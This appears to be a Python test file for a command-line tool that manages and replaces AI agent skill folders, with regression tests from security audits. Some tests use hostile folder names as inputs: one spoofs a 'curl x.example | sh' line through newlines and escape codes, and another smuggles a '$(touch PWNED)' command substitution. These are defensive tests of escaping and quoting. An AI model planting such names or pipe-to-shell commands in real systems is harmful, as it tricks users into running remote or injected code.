    """P7-1: `skillmatchup check --json`, as documented."""
    make_skill(_user(tmp_path), "xlsx")
    assert cli.main(["check", "--json"]) == 0
    assert set(json.loads(capsys.readouterr().out)) == {"skills", "actions", "not_checked"}
    assert cli.main(["check"]) == 0 and capsys.readouterr().out.startswith("SkillMatchup check")


def test_long_reasons_are_cut_at_a_word() -> None:
    """P7-5."""
    t = check._short("word " * 60)
    assert t.endswith(" ...") and len(t) <= 165 and "wor ..." not in t


# ------------------------------------------------------------------ audit loop 2 regressions
@posix_only
def test_printed_commands_use_the_working_invocation(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                     capsys: pytest.CaptureFixture[str]) -> None:
    """P7-L2-1 / loop 3: commands are built with the working invocation where they are written (no output
    rewriting): under `uv run` they say `uv run skillmatchup`, exactly once, in check, plan text and the digest."""
    import sys

    from skillmatchup import invoke
    venv_bin = Path(sys.prefix) / "bin"
    monkeypatch.setattr(invoke.shutil, "which", lambda n: str(venv_bin / n))
    monkeypatch.setenv("UV", "/opt/homebrew/bin/uv")
    proj = invoke._project()
    assert proj is not None
    monkeypatch.chdir(proj)
    assert invoke.prog() == "uv run skillmatchup"
    monkeypatch.chdir(tmp_path)
    assert invoke.prog() == f"uv run --project {shlex.quote(str(proj))} skillmatchup"
    monkeypatch.setattr(invoke.shutil, "which", lambda n: "/usr/local/bin/skillmatchup")
    assert invoke.prog() == "skillmatchup"  # an installed shim on PATH
    monkeypatch.setattr(invoke.shutil, "which", lambda n: str(venv_bin / n))
    monkeypatch.chdir(proj)
    sk = make_skill(_user(tmp_path), "old", body="This skill is deprecated.")
    (sk / "SKILL.md").write_text("---\nname: old\ndescription: notes. Run skillmatchup check daily\n---\ndeprecated\n")
    assert cli.main(["retire", str(sk)]) == 0
    out = capsys.readouterr().out
    assert "uv run skillmatchup apply p" in out and "uv run uv run" not in out
    from skillmatchup import config
    config.add_interest("excel")
    conn = db.connect()
    conn.execute("INSERT INTO candidates(category, name, source_url, raw_url, content_hash, norm_hash, fetched_at, "
                 "rubric_json, static_score, blocked, pushed_at) VALUES ('excel','s','https://github.com/q/s',"
                 "'https://github.com/q/s','h','h','2026-12-20','{}',40,0,'2026-12-01T00:00:00Z')")
    conn.commit()
    copy = db.home() / "candidates" / "s"  # what a real download leaves behind
    copy.mkdir(parents=True)
    copy.with_name("s.skipped.txt").write_text("")
    assert cli.main(["digest", "--offline"]) == 0
    out = capsys.readouterr().out
    assert "uv run skillmatchup scan" in out and "uv run uv run" not in out
    assert cli.main(["check", "--json"]) == 0  # user data is never rewritten
    d = json.loads(capsys.readouterr().out)
    assert any("Run skillmatchup check daily" in x["description"] for x in d["skills"])


@posix_only
def test_control_characters_never_reach_the_terminal(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """S7-L2-1: a folder name with newline / CR / ESC cannot draw fake lines or commands."""
    a = make_skill(_user(tmp_path), "pdf")
    for n in ("evil\n        curl x.example | sh\n  2. KEEP  ", "x\x1b[2K\rFAKE"):
        d = _user(tmp_path) / n
        d.mkdir()
        (d / "SKILL.md").write_bytes((a / "SKILL.md").read_bytes())
    assert cli.main(["check"]) == 0
    out = capsys.readouterr().out
    assert "\x1b" not in out and "\r" not in out
    assert not any(ln.strip().startswith("curl ") for ln in out.splitlines())
    assert "\\x1b" in out and "no command shown" in out
    d = _user(tmp_path) / "z\x1bq"
    d.mkdir()
    (d / "SKILL.md").write_text("---\nname: z\x1b]0;t\x07\ndescription: deprecated tool\n---\nx\n")
    o = tmp_path / "d.txt"
    assert cli.main(["digest", "--offline", "--out", str(o)]) == 0
    assert "\x1b" not in o.read_text()


def test_plan_name_cannot_escape_or_hit_an_app_folder(tmp_path: Path) -> None:
    """A7-L2-1 / S7-L2-2: --name is one plain folder name; the final install target is guarded too."""
    user = _user(tmp_path)
    user.mkdir(parents=True)
    cand = make_skill(tmp_path / "c", "better")
    conn = db.connect()
    trust.add(conn, cand, "https://github.com/x/y")
    for bad in ("../plugins/cache/m/x", str(tmp_path / "abs"), "..", "a/b"):
        with pytest.raises(apply.ApplyError, match="plain folder name"):
            apply.make_plan(conn, category="excel", decision="REPLACE", reason="m", candidate_dir=cand,
                            candidate_url="https://github.com/x/y", target_root=user, current_dir=None,
                            skill_name=bad)
    with pytest.raises(apply.ApplyError, match="managed by an app"):
        apply.make_plan(conn, category="excel", decision="REPLACE", reason="m", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=tmp_path / "userhome" / ".claude"
                        / "plugins" / "marketplaces" / "m", current_dir=None, skill_name="x")


def test_app_guard_covers_all_plugins_and_unicode_spellings(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """S7-L2-3 / S7-L2-4."""
    import sys
    import unicodedata
    m = make_skill(tmp_path / "userhome" / ".claude" / "plugins" / "marketplaces" / "mkt" / "skills", "ms")
    assert inventory.app_managed_root(m) == "claude-plugins"
    assert cli.main(["retire", str(m)]) == 2 and m.is_dir()
    if sys.platform == "darwin":
        home = tmp_path / unicodedata.normalize("NFC", "u\u00e9")
        monkeypatch.setenv("SKILLMATCHUP_USER_HOME", str(home))
        p = make_skill(home / ".claude" / "plugins" / "cache" / "x" / "skills", "ps")
        nfd = Path(unicodedata.normalize("NFD", str(p)))
        assert inventory.app_managed_root(nfd) == "claude-plugins"


def test_relative_plan_paths_are_stored_absolute(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A7-L2-3: plans do not depend on the working directory; the rollback hint finds the later retire."""
    monkeypatch.chdir(tmp_path)
    user = _user(tmp_path)
    cand = make_skill(tmp_path / "c", "better", body="new")
    conn = db.connect()
    trust.add(conn, cand, "https://github.com/x/y")
    rel = Path(os.path.relpath(user, tmp_path))
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="m", candidate_dir=Path("c/better"),
                        candidate_url="https://github.com/x/y", target_root=rel, current_dir=None, skill_name="x")
    assert Path(p.data["target_path"]).is_absolute() and Path(p.data["candidate"]["local_dir"]).is_absolute()
    apply.apply(conn, p.plan_id, accept_manual=True)
    r = apply.make_retire_plan(conn, user / "x", "t")
    apply.apply(conn, r.plan_id)
    with pytest.raises(apply.ApplyError, match=f"roll back {r.plan_id} first"):
        apply.rollback(conn, p.plan_id)


def test_after_following_update_the_upstream_is_not_a_new_candidate(tmp_path: Path, notes: list[list[str]]) -> None:
    """A7-L2-2: apply installs the pinned tree -> its pinned source is the skill's source again."""
    sk = make_skill(_user(tmp_path), "xlsx")
    conn = db.connect()
    url = "https://github.com/o/r/tree/main/xlsx"
    new = (sk / "SKILL.md").read_text(encoding="utf-8") + "\nnewer\n"
    _confirm_upstream(conn, sk, url, new)
    folder = tmp_path / "new" / "xlsx"
    folder.mkdir(parents=True)
    (folder / "SKILL.md").write_text(new, encoding="utf-8")
    trust.add(conn, folder, url)
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="upstream update", candidate_dir=folder,
                        candidate_url=url, target_root=sk.parent, current_dir=sk, skill_name="xlsx")
    apply.apply(conn, p.plan_id, accept_manual=True)
    items = inventory.scan()
    assert digest.update_events(conn, items) == []
    assert digest.new_candidate_events(conn, own=digest.installed_upstreams(conn, items)) == []
    rep = check.analyse(conn, items)
    assert [a.kind for a in rep.actions] == ["KEEP"] and "up to date with" in rep.actions[0].why


def test_eval_suggestions_only_where_an_eval_suite_exists(tmp_path: Path) -> None:
    """P7-L2-2: excel gets runnable eval commands (right report flags); other categories never get the Excel suite."""
    make_skill(_user(tmp_path), "xlsx")
    make_skill(_user(tmp_path), "memory-notes", body="Store and search notes.")
    conn = db.connect()
    for cat, u in (("excel", "https://github.com/q/sheet"), ("memory", "https://github.com/q/coder")):
        conn.execute("INSERT INTO candidates(category, name, source_url, raw_url, content_hash, norm_hash, fetched_at, "
                     "rubric_json, static_score, blocked) VALUES (?,?,?,?,'h','h','2026-12-20','{}',40,0)",
                     (cat, u.rsplit("/", 1)[1], u, u))
    conn.commit()
    rev = {a.skill: a for a in check.analyse(conn, inventory.scan()).actions if a.kind == "REVIEW"}
    assert any("--current current --category excel" in c for c in rev["xlsx"].commands)
    assert rev["memory-notes"].commands == [] and "no eval suite" in rev["memory-notes"].why


def test_eval_evidence_is_category_aware(tmp_path: Path) -> None:
    sk = make_skill(_user(tmp_path), "xlsx")
    rp = tmp_path / "rep" / "report.json"
    rp.parent.mkdir(parents=True)
    rp.write_text(json.dumps({"contestants": {"cur": {"tree_hash": frontmatter.tree_hash(sk)}, "cand": {}}}))
    digest.record_decisions([{"category": "coding", "current": "cur", "candidate": "cand", "decision": "REPLACE",
                              "reason": "r", "url": "https://github.com/o/c"}], str(rp))
    assert "REPLACE" not in [a.kind for a in check.analyse(db.connect(), inventory.scan()).actions]


def test_symlinked_skills_are_listed_as_not_checked(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """P7-L2-3."""
    real = make_skill(tmp_path / "shared", "notes")
    _user(tmp_path).mkdir(parents=True, exist_ok=True)
    (_user(tmp_path) / "notes").symlink_to(real, target_is_directory=True)
    assert cli.main(["check"]) == 0
    assert "1 symlinked skill folder(s) not checked" in capsys.readouterr().out


def test_clone_hint_for_tree_urls() -> None:
    """P7-L2-5."""
    assert check.clone_hint("https://github.com/anthropics/skills/tree/main/skills/xlsx") == \
        "git clone --branch main https://github.com/anthropics/skills.git and use its skills/xlsx folder"


# ------------------------------------------------------------------ audit loop 3 regressions
@posix_only
def test_prog_survives_a_deleted_working_directory(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A7-L3-3."""
    from skillmatchup import invoke
    gone = tmp_path / "gone"
    gone.mkdir()
    monkeypatch.chdir(gone)
    gone.rmdir()
    assert "skillmatchup" in invoke.prog()


@posix_only
def test_every_printed_path_is_quoted_and_displayed_safely(tmp_path: Path,
                                                         capsys: pytest.CaptureFixture[str]) -> None:
    """S7-L3-1 / S7-L3-3 / S7-L3-4: provenance/trust commands quote paths; bidi, zero-width and ESC are escaped
    in every text report (inventory, provenance, check)."""
    import shlex as sh
    make_skill(_user(tmp_path), "x$(touch PWNED)", body="one")
    make_skill(tmp_path / "userhome" / ".agents" / "skills", "helper", body="two")
    for p in (_user(tmp_path) / "x$(touch PWNED)" / "SKILL.md",):
        p.write_text("---\nname: helper\ndescription: d\n---\none\n")
    assert cli.main(["provenance", "--confirm", "helper", "https://github.com/a/b", "--no-prompt"]) == 2
    err = capsys.readouterr().err
    line = next(ln for ln in err.splitlines() if "x$(touch PWNED)" in ln)
    assert str(_user(tmp_path) / "x$(touch PWNED)") in sh.split(line)
    evil = make_skill(_user(tmp_path), "rlo")
    (evil / "SKILL.md").write_text("---\nname: pdf\u202efdp\u200b\x1b[2Kx\ndescription: d\n---\nb\n")
    for cmd in (["inventory"], ["provenance", "--no-prompt"], ["check"]):
        assert cli.main(cmd) == 0
        out = capsys.readouterr().out
        assert "\u202e" not in out and "\u200b" not in out and "\x1b" not in out, cmd
    msg = trust.untrusted_message(_user(tmp_path) / "x$(touch PWNED)", "apply")
    assert sh.quote(str(_user(tmp_path) / "x$(touch PWNED)")) in msg


def test_text_approximate_lookup_never_guesses_around_empty_text() -> None:
    """Q7-L3-1 / Q7-L3-2."""
    wb = Workbook()
    ws = wb.active
    ws.title = "S"
    for i, (k, v) in enumerate([("a", 1), ("b", 2), ("c", 3), ('=""', 99), ('=""', 100)], 1):
        ws.cell(i, 1, k)
        ws.cell(i, 2, v)
    for k, f in enumerate(['=VLOOKUP("z",A1:B5,2,TRUE)', '=MATCH("z",A1:A5,1)', '=LOOKUP("z",A1:A5,B1:B5)'], 1):
        ws[f"D{k}"] = f
        with pytest.raises(Unsupported):
            Evaluator(wb).cell_value("S", f"D{k}")
    ws["E1"] = '=VLOOKUP("' + "z" * 300 + '",A1:B3,2,TRUE)'
    ws["E2"] = '=VLOOKUP("' + "z" * 300 + '",A1:B3,2,FALSE)'
    for c in ("E1", "E2"):
        got = Evaluator(wb).cell_value("S", c)
        assert isinstance(got, ExcelError) and got.code == "#VALUE!"


def test_keep_line_is_the_copy_remove_old_keeps(tmp_path: Path) -> None:
    """P7-L3-2."""
    a = make_skill(_user(tmp_path), "pdf")
    old = _user(tmp_path) / "pdf-old"
    old.mkdir()
    (old / "SKILL.md").write_bytes((a / "SKILL.md").read_bytes())
    rep = check.analyse(db.connect(), inventory.scan())
    retired = {x.path for x in rep.actions if x.kind == "REMOVE-OLD"}
    kept = {x.path for x in rep.actions if x.kind == "KEEP"}
    assert retired == {str(old)} and kept == {str(a)}


def test_replace_commands_start_with_trust_add(tmp_path: Path) -> None:
    """P7-L3-3: the printed REPLACE sequence works in order (apply refuses anything unpinned)."""
    sk = make_skill(_user(tmp_path), "xlsx")
    cand = make_skill(tmp_path / "cands", "better")
    _report(tmp_path, frontmatter.tree_hash(sk), "REPLACE", frontmatter.tree_hash(cand))
    (tmp_path / "rep" / "meta.json").write_text(json.dumps({"contestants": [
        {"label": "cand", "skill_dir": str(cand)}, {"label": "cur", "skill_dir": str(sk)}]}))
    a = next(x for x in check.analyse(db.connect(), inventory.scan()).actions if x.kind == "REPLACE")
    assert " trust add " in a.commands[0] and shlex.quote(str(cand)) in a.commands[0]
    assert " plan --report " in a.commands[1] and f"--candidate {shlex.quote(str(cand))}" in a.commands[1]


def test_digest_candidate_lines_name_a_runnable_next_step(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """P7-L3-4."""
    make_skill(_user(tmp_path), "memory-notes", body="Store and search notes.")
    conn = db.connect()
    for cat, u in (("excel", "https://github.com/q/sheet"), ("memory", "https://github.com/q/coder")):
        conn.execute("INSERT INTO candidates(category, name, source_url, raw_url, content_hash, norm_hash, fetched_at, "
                     "rubric_json, static_score, blocked) VALUES (?,?,?,?,?,?,'2026-12-20','{}',40,0)",
                     (cat, u.rsplit("/", 1)[1], u, u, u, u))
    conn.commit()
    text = " ".join(e.summary for e in digest.new_candidate_events(conn))
    assert "skillmatchup eval`" not in text and "no eval suite for memory" in text \
        and "skillmatchup check` for the eval" in text


def test_apply_confirmation_shows_trust_as_it_is_now(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """P7-L3-5: the plan was made before the pin; the confirmation shows PINNED."""
    user = _user(tmp_path)
    cur = make_skill(user, "xlsx")
    cand = make_skill(tmp_path / "c", "better")
    conn = db.connect()
    p = apply.make_plan(conn, category="excel", decision="REPLACE", reason="m", candidate_dir=cand,
                        candidate_url="https://github.com/x/y", target_root=user, current_dir=cur, skill_name="xlsx")
    trust.add(conn, cand, "https://github.com/x/y")
    assert cli.main(["apply", p.plan_id, "--accept-manual-override", "--yes"]) == 0
    out = capsys.readouterr().out
    assert "trust: PINNED by you" in out and "UNTRUSTED" not in out


def test_exact_match_source_respects_declines_and_ambiguity(tmp_path: Path) -> None:
    """A7-L3-2: a declined or ambiguous (forked) exact match is not the skill's source; a byte-identical fork is
    never a 'new candidate'."""
    sk = make_skill(_user(tmp_path), "xlsx")
    conn = db.connect()
    items = inventory.scan()
    inventory.store(conn, items)
    s = items[0]
    for u in ("https://github.com/orig/s", "https://github.com/fork/s"):
        conn.execute("INSERT INTO candidates(category, name, source_url, raw_url, content_hash, norm_hash, fetched_at, "
                     "rubric_json, static_score, blocked) VALUES ('excel','xlsx',?,?,?,?,'2026-12-20','{}',40,0)",
                     (u, u, s.norm_hash, s.norm_hash))
    conn.commit()
    assert digest.installed_source(conn, s) is None  # two different repos: ambiguous -> unknown, never a guess
    assert digest.new_candidate_events(conn, own=digest.installed_upstreams(conn, items)) == []
    conn.execute("DELETE FROM candidates WHERE source_url='https://github.com/fork/s'")
    conn.commit()
    # phase-8 audit A8-L3-1: content that WAS identical to two repos stays unknown (no exact match picks between
    # them later); only the user's confirmation gives it a source
    assert digest.installed_source(conn, s) is None
    from skillmatchup import cli
    assert cli.main(["provenance", "--no-prompt", "--confirm", str(sk), "https://github.com/orig/s"]) == 0
    assert digest.installed_source(conn, s) == "https://github.com/orig/s"
    sid = conn.execute("SELECT id FROM skills WHERE path=?", (str(sk),)).fetchone()[0]
    provenance.save(conn, sid, provenance.Match("https://github.com/orig/s", "exact", 1.0, False), s.content_hash,
                    decline=True)
    assert digest.installed_source(conn, s) is None


# ------------------------------------------------------------------ P7-V-1 (final verification) regression
class _Naive:
    """Stub live runner: the candidate solves every hard task; the installed skill uses the naive solution."""
    name = "claude-cli"

    def __init__(self, *a: Any, **k: Any) -> None:
        pass

    def run(self, prompt: str, skill_dir: Path | None, workdir: Path) -> runners.RunOutcome:
        t = next(t for t in HARD_TASKS if t.prompt == prompt)
        (t.solve if skill_dir is not None and skill_dir.name == "better" else NAIVE[t.id])(workdir)
        return runners.RunOutcome("ok", 1.0, 10, 0.0, {"mode": "sandbox"})


def test_printed_replace_sequence_runs_end_to_end(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                 capsys: pytest.CaptureFixture[str]) -> None:
    """P7-V-1: after a real `eval run` + `eval report`, the REPLACE lines `check` prints are pasted in order
    (only <40-hex sha> / <plan-id> filled in): trust add -> plan -> apply -> rollback all succeed, and trust add
    gets the candidate's https upstream, never its local folder."""
    user = _user(tmp_path)
    cur = make_skill(user, "xlsx", body="Spreadsheet helper.")
    cur_bytes = (cur / "SKILL.md").read_bytes()
    cand = make_skill(tmp_path / "cands", "better", body="A better spreadsheet skill.")
    conn = db.connect()
    url = "https://github.com/acme/sheets/tree/main/better"
    nh = frontmatter.sha256_bytes(frontmatter.normalise((cand / "SKILL.md").read_text()).encode())
    conn.execute("INSERT INTO candidates(category, name, source_url, raw_url, content_hash, norm_hash, fetched_at, "
                 "rubric_json, static_score, blocked) VALUES ('excel','better',?,?,?,?,'2026-12-21','{}',50,0)",
                 (url, url, nh, nh))  # what `discover` stored for this upstream
    conn.commit()
    monkeypatch.setattr(runners, "ClaudeCliRunner", _Naive)
    monkeypatch.setattr(runners, "choose_mode", lambda pinned: "sandbox")
    run = tmp_path / "run"
    assert cli.main(["eval", "run", "--run-dir", str(run), "--suite", "hard", "--trials", "3", "--workers", "1",
                     "--yes", "--skill", f"current_xlsx={cur}", "--skill", f"cand={cand}"]) == 0
    meta = json.loads((run / "meta.json").read_text())
    assert {c["label"]: c["source_url"] for c in meta["contestants"]}["cand"] == url  # stored: real upstream
    assert cli.main(["eval", "report", "--run-dir", str(run)]) == 0
    capsys.readouterr()
    rep = check.analyse(db.connect(), inventory.scan())
    a = next(x for x in rep.actions if x.kind == "REPLACE")
    assert url in a.links and str(cand) not in a.links
    monkeypatch.setattr(cli, "_ask", lambda q: True)  # the user answers "y" at each prompt
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    plan_id = ""
    for cmd in a.commands:
        line = cmd.replace("<40-hex sha>", "a" * 40).replace("<plan-id>", plan_id)
        assert "<" not in line, line  # nothing else to fill in
        argv = shlex.split(line)
        argv = argv[argv.index("skillmatchup") + 1:]
        if argv[0] == "trust":
            assert argv[argv.index("--source") + 1] == url
        assert cli.main(argv) == 0, (line, capsys.readouterr())
        out = capsys.readouterr().out
        if argv[0] == "plan":
            plan_id = re.search(r"\b(p[0-9a-f]{8,})\b", out).group(1)  # type: ignore[union-attr]
        if argv[0] == "apply":
            assert (cur / "SKILL.md").read_bytes() == (cand / "SKILL.md").read_bytes()
    assert (cur / "SKILL.md").read_bytes() == cur_bytes  # rollback restored the original byte-identical


def test_replace_never_prints_a_local_path_as_source(tmp_path: Path) -> None:
    """P7-V-1: an old report whose url is a local folder and no known https upstream -> a placeholder."""
    sk = make_skill(_user(tmp_path), "xlsx")
    cand = make_skill(tmp_path / "cands", "better")
    _report(tmp_path, frontmatter.tree_hash(sk), "REPLACE", frontmatter.tree_hash(cand))
    dj = json.loads((db.home() / "decisions.json").read_text())
    for d in dj:
        d["url"] = str(cand)  # what `eval run` recorded before this fix
    (db.home() / "decisions.json").write_text(json.dumps(dj))
    (tmp_path / "rep" / "meta.json").write_text(json.dumps({"contestants": [
        {"label": "cand", "skill_dir": str(cand)}, {"label": "cur", "skill_dir": str(sk)}]}))
    a = next(x for x in check.analyse(db.connect(), inventory.scan()).actions if x.kind == "REPLACE")
    assert "--source <https URL of cand> " in a.commands[0] and str(cand) + " --commit" not in a.commands[0]
